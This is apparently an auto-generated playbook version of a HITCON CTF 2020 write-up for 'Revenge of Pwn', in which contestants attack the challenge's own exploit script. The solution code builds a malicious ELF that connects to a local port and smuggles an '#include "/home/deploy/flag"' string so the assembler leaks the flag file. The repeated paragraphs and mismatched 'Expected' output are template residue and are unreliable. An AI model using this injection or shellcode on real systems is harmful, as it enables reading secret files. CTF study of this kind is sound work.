# Revenge of Pwn

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-84330B1C1D6D125F`
> Repository: FrenchRoomba/ctf-writeup-HITCON-CTF-2020
> Original path: revenge-of-pwn/README.md
> Source: https://github.com/FrenchRoomba/ctf-writeup-HITCON-CTF-2020/blob/0cfe3b00bd27a0fdef49e9bd233914674475bf3c/revenge-of-pwn/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** Unknown
**Difficulty:** 

## Description

Have you ever thought those challenges you pwned may retaliate someday? nc {target_ip} 9427 revenge_of_pwn-255196bb99d75512732a4109f154103b4bc428e6e29e2cdcc69e44aee67ea75f.tar.gz

## Concept

Have you ever thought those challenges you pwned may retaliate someday? nc {target_ip} 9427 revenge_of_pwn-255196bb99d75512732a4109f154103b4bc428e6e29e2cdcc69e44aee67ea75f.tar.gz

## Objective

Reproduce the documented solution for Revenge of Pwn and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- README.md (from the challenge files)
- README.md (from the challenge files) (command 2)
- Solution
- Solution (command 2)

## Tools

netcat, pwntools, file

## Phases

### analysis: README.md (from the challenge files)

exploit.py is able to exploit chal/vuln. Now you have the chance to *replace* the binary listening on 1337 port, and you need to pwn the script who is pwning your binary! The flag is located at /home/deploy/flag, which is readable by exploit.py.

Documented artifact:
exploit.py --- pwn --->   chal/vuln
                       127.0.0.1:1337

### analysis: README.md (from the challenge files) (command 2)

exploit.py is able to exploit chal/vuln. Now you have the chance to *replace* the binary listening on 1337 port, and you need to pwn the script who is pwning your binary! The flag is located at /home/deploy/flag, which is readable by exploit.py.

Documented artifact:
exploit.py --- (will try to) pwn --->  
    ^                                     127.0.0.1:1337
    |
    |
you need to pwn this

### exploitation: Solution

We need to coax exploit.py into giving us a copy of the flag, which it can read. To get started, we need to understand the exploit.py script itself. Looking through the source, there are only a few places where we get a chance to specify user input. They are as follows: Now all we need to do is find something we can put in the assembly that when assembled, will let us see the flag. The simpliest option here is just to #include flag.txt, though there are some other options that result in the flag

```py
stk = int(r.recvline(), 16)
log.info('stk @ ' + hex(stk))
# some time later
shellcraft.read('rbp', stk + 48, 100) +
shellcraft.mov('rax', stk + 48) + 'jmp rax'
r.send(b'@' * 40 + p64(stk+48) + stage1)
```

**Expected:** ELF size? (MAX: 6144)
9999
¯\_(ツ)_/¯

### exploitation: Solution (command 2)

We need to coax exploit.py into giving us a copy of the flag, which it can read. To get started, we need to understand the exploit.py script itself. Looking through the source, there are only a few places where we get a chance to specify user input. They are as follows: Now all we need to do is find something we can put in the assembly that when assembled, will let us see the flag. The simpliest option here is just to #include flag.txt, though there are some other options that result in the flag

```py
d = str(s.recvuntil('@')[:-1], 'ascii')
log.info('sock fd @ ' + fd)
stage2 = asm(shellcraft.stager(fd, 0x4000))
```

**Expected:** ELF size? (MAX: 6144)
9999
¯\_(ツ)_/¯

### exploitation: Solution (command 3)

We need to coax exploit.py into giving us a copy of the flag, which it can read. To get started, we need to understand the exploit.py script itself. Looking through the source, there are only a few places where we get a chance to specify user input. They are as follows: Now all we need to do is find something we can put in the assembly that when assembled, will let us see the flag. The simpliest option here is just to #include flag.txt, though there are some other options that result in the flag

```py
from pwn import *
context.arch = 'amd64'

stk = "stack address @ 0x1\n"
evil_str = "1\n#include \"/home/deploy/flag\"@"

elf = make_elf(
    asm(
        shellcraft.pushstr(stk) +
        shellcraft.write(1, 'rsp', len(stk)) +
        """
        MOV    rcx, 5000000000
L1:
DEC    rcx
JNZ    L1
        """ +
        shellcraft.amd64.connect('127.0.0.1', 31337) +
        shellcraft.pushstr(evil_str) +
        shellcraft.write('rbp', 'rsp', len(evil_str)) +
        shellcraft.read('rbp', 'rsp', 10000) +
        shellcraft.write('rbp', 'rsp', 10000)
    )
)

io=remote("{target_ip}", 9427)

io.recvuntil('ELF size? (MAX: 6144)')
io.sendline(str(len(elf)))
io.send(elf)
io.stream()
```

**Expected:** ELF size? (MAX: 6144)
9999
¯\_(ツ)_/¯

## Source

- Repository: `FrenchRoomba/ctf-writeup-HITCON-CTF-2020`
- Path: `revenge-of-pwn/README.md`
- Commit: `0cfe3b00bd27a0fdef49e9bd233914674475bf3c`
- URL: https://github.com/FrenchRoomba/ctf-writeup-HITCON-CTF-2020/blob/0cfe3b00bd27a0fdef49e9bd233914674475bf3c/revenge-of-pwn/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
